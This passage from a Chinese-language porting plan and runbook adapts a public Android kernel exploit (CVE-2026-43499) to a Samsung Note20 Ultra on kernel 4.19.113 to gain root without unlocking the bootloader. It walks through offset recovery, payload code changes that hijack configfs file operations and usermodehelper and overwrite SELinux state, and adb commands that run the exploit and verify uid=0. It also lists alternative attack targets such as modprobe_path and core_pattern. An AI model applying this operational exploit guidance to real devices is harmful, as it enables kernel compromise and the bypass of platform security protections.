- `kptr_restrict`、`perf_event_paranoid`、`getenforce`、`ro.boot.verifiedbootstate`。

**门禁 G0**：
- [ ] 机型是 Note20U，且 `uname -r` 匹配 `4.19.113`；
- [ ] 能拿到精确 build 号；
- [ ] `/dev/ashmem` 存在（不存在则整条 fops 路线要换目标，见 §8 Plan B）；
- [ ] 设备有可用 adb shell，`/data/local/tmp` 可写可执行。

### P1 固件与内核镜像（0.5–1 天）

**目标**：拿到与设备**逐字匹配**的 `boot.img`，提取 raw ARM64 `Image`。

**操作**：

1. 用 Bifrost / samloader / Frija 下载对应型号、CSC、PDA 的完整固件（四件套）。
2. 解出 `AP_*.tar.md5` 里的 `boot.img.lz4`。
3. 解压/解包：

```powershell
python .\scripts\extract-kernel.py --boot boot.img.lz4 --outdir .\out\c2q-<build>
```

脚本会：
- 解 LZ4 frame（内置纯 Python 解码，或调用 `lz4.exe`）；
- 解析 Android boot header v0–v4；
- 取出 kernel（raw/gzip/lz4 自适应）；
- 校验 ARM64 `Image` magic，打印 `text_offset` / `image_size` / `flags`；
- 生成 `Image`、`boot.json`。

4. 如果有 Linux/WSL，装 `vmlinux-to-elf`，把 `Image` 还原成带符号的 ELF：

```sh
pip install vmlinux-to-elf
vmlinux-to-elf Image vmlinux.elf
llvm-nm --numeric-sort vmlinux.elf > vmlinux.nm
```

5. 再用脚本对 `vmlinux.elf` 提符号：

```powershell
python .\scripts\extract-kernel.py --elf .\out\c2q-<build>\vmlinux.elf --symbols
```

**门禁 G1**：
- [ ] `Image` 的 banner 含 `4.19.113` 和目标 build；
- [ ] `vmlinux.elf` 能列出 `init_task`、`ashmem_misc`、`ashmem_fops`、`configfs_read_file`、`configfs_write_bin_file`、`call_usermodehelper_exec_work`、`system_unbound_wq`、`nfulnl_logger`、`selinux_state`；**静态符号缺失时**（`KALLSYMS_ALL=n`），从 `configfs_file_operations.read`、`ashmem_misc.fops`、`call_usermodehelper_setup` 的 `INIT_WORK` 反推；
- [ ] 能从 `sboot.bin.lz4` 或 DTB 推出 `P0_PHYS_OFFSET` / `P0_KERNEL_PHYS_LOAD`；
- [ ] 确认 `rt_mutex_adjust_prio_chain` / `rt_mutex_dequeue` 没有被回填修复。

### P2 符号与偏移（1–2 天）

**目标**：把 `target.h` 里所有 `TODO` 变成有出处的数字。

**做法（双证）**：

1. **源码构建**：三星开源站下载对应型号的 4.19.113 内核源码；用目标 `defconfig`（从固件或源码里找）构建 `vmlinux`（可开 `CONFIG_DEBUG_INFO_BTF=y` 方便本地 `pahole`，但不要改变被利用结构体的布局）。
2. **目标反汇编**：用 `llvm-objdump` 对 `vmlinux.elf` 反汇编关键函数，确认每个字段偏移：
   - `rt_mutex_adjust_prio_chain` / `rt_mutex_dequeue` / `task_top_pi_waiter`；
   - `call_usermodehelper_exec_work`（确认 `subprocess_info` 的 `file`/`pid`/`path` 偏移）；
   - `configfs_read_file` / `configfs_write_bin_file`（确认 `needs_read_fill`、`bin_buffer`、`bin_buffer_size`）；
   - `ashmem_ioctl` / `ashmem_read_iter`（确认 ashmem_area 的 name 偏移与可塑性）；
   - `selinux_set_enforce` / `sel_enforce`（确认 `selinux_state.enforcing` 偏移与 DEVELOP）。
3. **偏移表**：填 `targets/c2q-4.19.113/target.h`，每个值写“符号/公式/证据（源码行或反汇编地址）”。

**门禁 G2**：
- [ ] `target.h` 每个常量都有双证；
- [ ] `static_assert(sizeof(struct subprocess_info)==0x70)`、`sizeof(configfs_buffer)==0x58` 等编译期断言通过；
- [ ] P0 候选表（`p0_fingerprint.h`）由目标 `Image` 生成并回读校验 256 个 qword；
- [ ] `file_operations` 偏移用目标源码 `offsetof` 生成，不手抄。

### P3 payload 移植（2–3 天）

**目标**：把 Root My Galaxy 的 4.19 不兼容点改掉，编出 `c2q-4.19.113/cve-2026-43499-app.so`。

**操作**：

```sh
git clone https://github.com/BuSung-dev/Root-My-Galaxy-Payloads
cd Root-My-Galaxy-Payloads
mkdir -p src/targets/c2q-4.19.113
cp /path/to/target.h  src/targets/c2q-4.19.113/
cp /path/to/p0_fingerprint.h src/targets/c2q-4.19.113/
make TARGET=c2q-4.19.113 ANDROID_NDK_HOME=/path/to/android-ndk-r29 release
```

需要改的代码点（按优先级）：

1. **`root.c`**：换成 §4.1 的 4.19 `subprocess_info`；`ROOT_UMH_PATH` 指向 `/data/local/tmp/cve-2026-43499-root`；`SELINUX_ENFORCING` 写失败时降级为“继续 UMH”。
2. **`fops.c`**：4.19 没有 `configfs_read_iter`/`configfs_bin_write_iter`，改为 `configfs_read_file`/`configfs_write_bin_file`；伪 fops 的 `.read/.write` 槽位；`audit_fake_fops_table` 的 expected 表按 4.19 重写。
3. **`common.h` / target.h**：`CONFIGFS_*` 符号改 legacy；`CFG_*` 偏移改 4.19；`FOPS_*` 偏移按 4.19；`LEGACY_RT_MUTEX_WAITER=1`。
4. **`slide.c` / `slide_app.c`**：4.19 无 `sched_blocked_reason`，强制走 `APP_PHYS_P0_ORACLE`；若 `KernelSnitch` 依赖 `futex_hashsize`/`__futex_hash`（4.19 没有），需要换堆定位方案或改 KernelSnitch 的哈希表参数。
5. **`pipe.c`**：4.19 `pipe_buffer` 布局与 5.10 基本一致（page 0x0/offset 0x8/len 0xc/ops 0x10/flags 0x18/private 0x20），但 `pipe_inode_info`/`pipe_buf_operations` 偏移要按 4.19 确认。
6. **`preload.c` / `su_daemon.c`**：如果复用 S9180 helper 不通过签名校验，就用这两份源码编自己的 helper；`su_daemon` 的 socket 路径、`--umh` 参数、`setresuid` 逻辑保持。

**门禁 G3**：
- [ ] `make` 通过，产物大小与 `nm -D` 导出符号符合预期（`run_exploit` 存在）；
- [ ] `llvm-readelf -n` / `file` 确认是 AArch64 PIE，API level ≤ 33；
- [ ] 所有 `static_assert` 通过；
- [ ] 在 QEMU/模拟器上至少能跑到“加载 payload、打印版本、不崩”；
- [ ] P0 表、fops 表、UMH 结构在离线审计中逐项对上。

### P4 真机 bring-up（2–4 天，概率性）

**目标**：第一次真正拿到 uid=0。

**操作（每次真实重启只跑一次）**：

```powershell
.\scripts\run-temp-root.ps1 -Serial <serial> -Payload .\out\c2q-4.19.113\cve-2026-43499-app.so
```

脚本做：

1. 校验机型/内核/build（不匹配直接拒绝）；
2. push helper + payload + 可选 offsets 到 `/data/local/tmp`；
3. `chmod 755`；
4. 以 `SLIDE_SOURCE=p0`、`EXPLOIT_ATTEMPTS=1`、`P0_ATTEMPT_TIMEOUT_SEC=115`、`EXPLOIT_ATTEMPT_TIMEOUT_SEC=600` 跑：
   ```sh
   /data/local/tmp/cve-2026-43499-root --run-payload /data/local/tmp/c2q.so /data/local/tmp/cve-2026-43499-root /data/local/tmp/c2q.log
   ```
5. 等设备回来，跑 `helper -c 'id; getenforce'` 验证；
6. 失败就拉日志，提示“重启后再试”，**绝不在同一次开机内跑第二遍**。

**判读日志**（关键行）：

```text
[app] loading verified payload=...
slide ... p0 ...
cfi ... misc_fops ...
root umh ... selinux=... old=...
root umh result wake=... complete=... retval=... socket=1
```

**门禁 G4**：
- [ ] `helper -c 'id'` 输出 `uid=0(root)`；
- [ ] `helper -c 'getenforce'` 为 `Permissive`，或至少 root 命令通道可用；
- [ ] `temp_su.sock` 存在，helper 能连续执行 3 条命令；
- [ ] 设备 5 分钟内不重启、不 panic。

**失败处理**：
- 黑屏/重启：等 1 分钟，重启后**换一次**再试；连续 3–4 次失败，回到 P2/P3 看日志，不要盲试。
- `selinux write/readback failed`：RKP/KDP 保护；改 root.c 为“跳过 SELinux 写，直接 UMH”，让 helper 自己 `setenforce 0`。
- `cfi misc_fops mismatch`：fops 表没写进去，检查 GhostLock 写原语/物理地址/slide。
- `root umh ... complete=0`：UMH work 没被调度，检查 `system_unbound_wq`/`pool` 偏移、worklist 插入、`work.data` 编码。

### P5 稳定化与交付（1–2 天）

- 固定“每次开机只跑一次”的节奏；可选 Termux:Boot 自启（参考 S9180 包）。
- 用 `scripts/verify-root.ps1` 复查 uid、socket、SELinux、dmesg 无 RKP fault。
- 清理：`/data/local/tmp` 的日志/临时 offset 文件；不要删 helper（删了当前 boot 的通道就没了）。
- 记录“成功/失败矩阵”：机型、build、次数、日志、是否重启。

### P6 可选：KSU late-load（5–10 天，风险高）

只有 P4 稳定后再考虑：

- 4.19 的 KernelSU 需要独立的 syscall hook（4.17+ ABI 可用上游 `__arm64_sys_*` 钩子，但 4.19 的 `sys_call_table` 是否可写、三星 RKP 是否保护 rodata 都要验证）；
- 需要三星 KDP 补丁（`prepare_ro_creds`、`kdp_assign_pgd`、`kdp_usecount_dec_and_test`、`task_defex_enforce`）；
- 需要精确 vermagic + 未导出符号运行时解析；
- 可能触发保护重启；**失败不要在同一次开机内反复试**。
- 如果目标只是“临时 root 跑命令”，P6 可以永远不做。

---

## 6. `target.h` 需要哪些常量

完整模板见 `targets/c2q-4.19.113/target.h`。这里只列“必须有出处”的项：

| 类别 | 常量 | 来源/公式 |
|---|---|---|
| 基址 | `KIMAGE_TEXT_BASE` | `vmlinux.elf` 的 `_text` / `nm` 基址 |
| 物理 | `P0_PHYS_OFFSET` / `P0_KERNEL_PHYS_LOAD` | DTB `/memory` + `sboot` 加载地址 + Image `text_offset` |
| 内存 | `PAGE_OFFSET` / `VMEMMAP_START` / `DIRECT_MAP_BASE/END` | `CONFIG_ARM64_VA_BITS` + `vmemmap_base`/`page_offset_base` 符号 |
| 结构 | `LEGACY_RT_MUTEX_WAITER`、waiter 偏移 | 4.19 `rtmutex_common.h` + 反汇编 |
| 结构 | `subprocess_info` 0x70 布局 | 4.19 `include/linux/umh.h` + `call_usermodehelper_exec_work` 反汇编 |
| 结构 | `configfs_buffer` 0x40/0x48/0x50 | 4.19 `fs/configfs/file.c` + `configfs_read_file`/`configfs_write_bin_file` 反汇编 |
| 结构 | `file_operations` 各槽位 | 4.19 `include/linux/fs.h` + `offsetof` 生成 |
| 符号 | `ashmem_misc`、`ashmem_fops`、`ashmem_*` | `nm`；`ASHMEM_MISC_FOPS = ashmem_misc + 0x10`（`miscdevice.fops`） |
| 符号 | `configfs_read_file`、`configfs_write_bin_file` | `nm` |
| 符号 | `noop_llseek`、`generic_file_splice_read`、`anon_pipe_buf_ops` | `nm` |
| 符号 | `call_usermodehelper_exec_work`、`system_unbound_wq` | `nm` |
| 符号 | `nfulnl_logger`（对象 + name 指针） | `nm` + 读对象首 qword |
| 符号 | `selinux_state`（+1） | `nm`；确认 `CONFIG_SECURITY_SELINUX_DEVELOP` |
| 符号 | `random_table` 的 `boot_id.data` 槽 | `nm random_table` + 扫 `procname=="boot_id"` 的 entry（`data` 在 entry+8） |
| 结构 | `task_struct` pi_lock/pi_waiters/pi_top_task/pi_blocked_on | 源码 + `pahole` + 反汇编 |
| 结构 | `struct page` / `pipe_buffer` / `pipe_inode_info` / workqueue | 源码 + `pahole`；`pahole` 缺失时用 `offsetof` 小程序 |
| 堆 | `MM_STRUCT_SZ` / `MM_ORDER` / `KMALLOC_*` / `SKB_DATA_DELTA` | 源码 + 运行时探测；KernelSnitch 参数 |

> 原则：**任何来自 5.15/S9180/A15 的数值都只能当“形状参考”，不能当目标值。** `target.h` 里每个数字旁边都要有 `/* src: ... */` 注释。

---

## 7. 运行手册（拿到 payload 之后）

### 7.1 一次性准备

```powershell
$adb = "C:\Users\SuperUser\Downloads\S9180-临时Root-便携包\bundle\adb\adb.exe"
& $adb push .\tools\cve-2026-43499-root /data/local/tmp/
& $adb push .\out\c2q-4.19.113\cve-2026-43499-app.so /data/local/tmp/c2q.so
& $adb shell "chmod 755 /data/local/tmp/cve-2026-43499-root"
```

### 7.2 跑一次（每次重启只一次）

```powershell
.\scripts\run-temp-root.ps1 -Serial <serial> -Payload .\out\c2q-4.19.113\cve-2026-43499-app.so
```

等价手工命令：

```sh
adb shell 'cd /data/local/tmp && SLIDE_SOURCE=p0 EXPLOIT_ATTEMPTS=1 P0_ATTEMPT_TIMEOUT_SEC=115 EXPLOIT_ATTEMPT_TIMEOUT_SEC=600 ./cve-2026-43499-root --run-payload ./c2q.so ./cve-2026-43499-root ./c2q.log'
```

### 7.3 验收

```sh
adb shell '/data/local/tmp/cve-2026-43499-root -c "id; getenforce; cat /proc/sys/kernel/random/boot_id"'
```

期望：

```
uid=0(root) gid=0(root) ...
Permissive
<uuid>
```

再跑三条命令确认通道稳定：

```sh
adb shell '/data/local/tmp/cve-2026-43499-root -c "echo ok1; id -u; echo ok2"'
```

### 7.4 失败/重启

```powershell
# 拉日志
& $adb pull /data/local/tmp/c2q.log .\out\c2q-4.19.113\
# 重启，等 1 分钟，再试一次（不要连续）
& $adb reboot
```

**铁律**：

1. 同一次开机内**不要跑第二次**（第二次更容易崩）。
2. 不要 `rmmod`、不要删 `/data/local/tmp` 里的 helper/payload。
3. 不要在 root 通道没稳之前 `setenforce 1`。
4. 不要 OTA/升级（会修漏洞 + 改 build/偏移）。
5. 不要 `fastboot oem unlock` / 刷 boot（会熔断 Knox，违背“免解 BL”）。

---

## 8. 风险、回退与 Plan B

### 8.1 风险

| 风险 | 概率 | 影响 | 缓解 |
|---|---|---|---|
| exploit 失败导致 panic/重启 | 高（同族 70%+） | 临时中断，重启恢复 | 每次重启只试一次；重要数据备份 |
| 数据损坏 | 中（社区有实案） | 可能丢数据 | 先备份；不要在唯一主力机上反复试 |
| SELinux 写不进去（RKP/KDP） | 中 | root 进程被域限制 | root.c 降级：跳过 SELinux 写，UMH 里 `setenforce 0` |
| `/dev/ashmem` 不可用/无权限 | 中 | fops 路线断裂 | Plan B（见下） |
| 4.19 无 `sched_blocked_reason` | 已确认 | tracefs 路线不可用 | P0 物理 oracle |
| KernelSnitch/futex hash 不兼容 4.19 | 中高 | 堆定位失败 | 换堆喷/换定位方案，或改用 4.14 式栈内 fake lock（需栈地址泄露） |
| hardened usercopy 拦截 configfs ARW | 中 | 读写失败 | 先确认 config；必要时只用 pipe physrw（但需要初始 ARW，见 Plan B） |
| 模块签名/KDP 阻止 KSU | 高 | 无法装模块 | 临时 root 不需要 KSU |
| 设备变砖 | 低（不写分区） | 严重 | 不刷机、不写 boot；只内存利用 |

### 8.2 Plan B：ashmem 路线失败怎么办

按优先级：

0. **先确认 KASLR 泄露本身能通**：P0/KernelSnitch 是 4.19 移植的最大不确定点。依次试：
   - `perf_event_open`（`perf_event_paranoid <= 2` 才有戏；`=3` 基本没戏）；
   - `/proc/kallsyms`（`kptr_restrict=0` 且 `KALLSYMS_ALL=y`）；
   - tracefs 其它事件 / `dmesg`（如果 shell 能读，找带内核指针的字段）；
   - 物理别名 + `boot_id` oracle（已知物理加载地址时，不需要 slide 先写 `.data`）；
   - 都不行就说明“先泄露 slide 再打”这条路要重做，别在 fops 上继续耗。
1. **换一个 shell 可打开的字符设备做 fops 宿主**：
   - `/dev/kgsl-3d0`（Adreno，c2q）；
   - `/dev/ion` / `/dev/dma_heap/*`；
   - `/dev/binder`（fops 签名不同，需另找 handler）；
   - 要求：有 `.read_iter` 或 `.read` 槽，且 `private_data` 可被 `ioctl`/`name` 塑形。
2. **换 fops handler**：4.19 没有 configfs iter，但可以找其它 `(file*, buf, count, ppos)` 且只依赖 `private_data` 的 handler（如 `simple_attr_read/write`、`seq_read` 的某些路径），构造受限读写。
3. **换初始写目标**：不用 ashmem fops，用 `modprobe_path`（如果 4.19 没开 `STATIC_USERMODEHELPER`）或 `core_pattern` 直接拿 root；这要求 GhostLock 写能落到 `.data` 且不被 RKP/KDP 保护。
4. **换漏洞**：如果 4.19 的 PI-futex 链被三星改得不可用，考虑同代其他漏洞（如 Qualcomm kgsl、Mali），但这是另一个项目。

### 8.3 Plan C：官方解锁（不推荐，但要说清楚）

- N986B（Exynos）可以 OEM 解锁 + 刷 Magisk patched boot，root 完整、可持久；代价是 **Knox 永久熔断**（Samsung Pay/银行/安全文件夹等失效），且违背“免解 BL”。
- N9860/N986U（Snapdragon）通常没有官方解锁通道，只能走漏洞。
- 如果用户的核心诉求是“能用 root”，而不是“绝不熔断”，Plan C 更省时间；但本文按“免解 BL”约束写。

---

## 9. 现在还缺什么（请提供）

**已完成**：固件识别、`Image`、`kernel.config`、`vmlinux.elf`（145,408 符号）、P0 表、符号偏移、`task_struct`/`subprocess_info`/`configfs_buffer`/`file_operations` 偏移。详见 [`targets/n9860-N9860ZCSDHYD1/README.md`](targets/n9860-N9860ZCSDHYD1/README.md)。

**还缺**：

1. **设备 adb 授权**（最急）
   ```sh
   adb devices
   # REDACTED_SERIAL  unauthorized
   ```
   在手机上解锁、点“允许 USB 调试”（勾“一律允许”），然后跑：
   ```powershell
   .\scripts\recon.ps1 -Serial REDACTED_SERIAL
   ```
   我需要它的 `/proc/iomem`（Kernel code 物理起始）和 `/proc/slabinfo`（`mm_struct` 行）来补 `P0_PHYS_OFFSET`、`MM_STRUCT_SZ`。
2. **构建环境**：WSL Ubuntu 目前 `wsl.exe` 报“拒绝访问”（`%LOCALAPPDATA%\Packages\...\LocalState` ACL 拒绝），或者需要 Android NDK r29。NDK 不在本机；我可以在拿到后编 payload。
3. **真机 A/B**：`SLIDE_PSELECT_WORD_SHIFT`、`SKB_DATA_DELTA` 只能真机试；每次重启只跑一次。

拿到 1 后，我可以直接补完 profile 的剩余项；拿到 2 后可以进 P3 编译；P4 真机必须设备在线。

---

## 10. 参考

- GhostLock 技术原文（NebuSec，CVE-2026-43499，含 Android 17 利用与三星 RKP 讨论）：
  <https://nebusec.ai/research/ionstack-part-3/>
- Root My Galaxy（三星线安装器）：
  <https://github.com/BuSung-dev/Root-My-Galaxy>
- Root My Galaxy Payloads（payload 源码、`docs/PORTING.md`、各机型 `target.h`）：
  <https://github.com/BuSung-dev/Root-My-Galaxy-Payloads>
- 公开 PoC（CyberMeowfia / IonStack / CVE-2026-43499）：
  <https://github.com/NebuSec/CyberMeowfia>
- Linux 4.19.113 `rtmutex_common.h`（waiter 0x50、prio/deadline）：
  <https://git.kernel.org/pub/scm/linux/kernel/git/stable/linux.git/plain/kernel/locking/rtmutex_common.h?h=v4.19.113>
- Linux 4.19 `include/linux/umh.h`（subprocess_info 含 file/pid）：
  <https://git.kernel.org/pub/scm/linux/kernel/git/stable/linux.git/plain/include/linux/umh.h?h=v4.19.113>
- Linux 4.19 `fs/configfs/file.c`（legacy read/write、configfs_buffer）：
  <https://git.kernel.org/pub/scm/linux/kernel/git/stable/linux.git/plain/fs/configfs/file.c?h=v4.19.113>
- Linux 4.19 `drivers/staging/android/ashmem.c`（read_iter、ashmem_fops）：
  <https://git.kernel.org/pub/scm/linux/kernel/git/stable/linux.git/plain/drivers/staging/android/ashmem.c?h=v4.19.113>
- 本目录原有 nabu 复盘：`../docs/03-poc-for-ai.md`、`../docs/01-root-to-ksu.md`、`../docs/02-selinux-zygisk-lsposed.md`

---

## 附录 A：本目录文件

```
note20u/
├── README.md                         # 本文
├── scripts/
│   ├── recon.ps1                     # P0 设备侦察（输出 JSON）
│   ├── extract-kernel.py             # P1 boot.img 解包 + P0 指纹 + 符号表
│   ├── run-temp-root.ps1             # P4 真机运行/验证/拉日志
│   └── verify-root.ps1               # P5 验收（uid/socket/SELinux/dmesg）
├── targets/
│   └── c2q-4.19.113/
│       ├── README.md                 # target 目录的移植清单
│       └── target.h                  # 4.19 模板（所有数值 TODO）
├── tools/
│   ├── cve-2026-43499-root           # 通用 root helper（API 35，先 --help 验证）
│   └── README.md                     # helper/payload 放置说明
└── out/                              # 运行产物（日志/Image/JSON）
```

## 附录 B：快速决策树

```
设备是 Note20U？
├─ 否 → 不要用本方案
└─ 是
   ├─ 内核不是 4.19.113？ → 重新核对；本方案只覆盖 4.19.113
   ├─ /dev/ashmem 不可用？ → Plan B（换 fops 宿主/换写目标）
   ├─ 有精确固件 boot.img？ ── 否 → 先下载固件（P1）
   │                          └─ 是 → 提 Image/符号（P1/P2）
   ├─ 有 NDK 构建机？ ── 否 → 先搭 WSL + NDK r29（P3）
   │                    └─ 是 → 编 payload（P3）
   └─ 设备在手？ ── 否 → 只能做到 P3；是 → P4 真机（每次重启只一次）
```
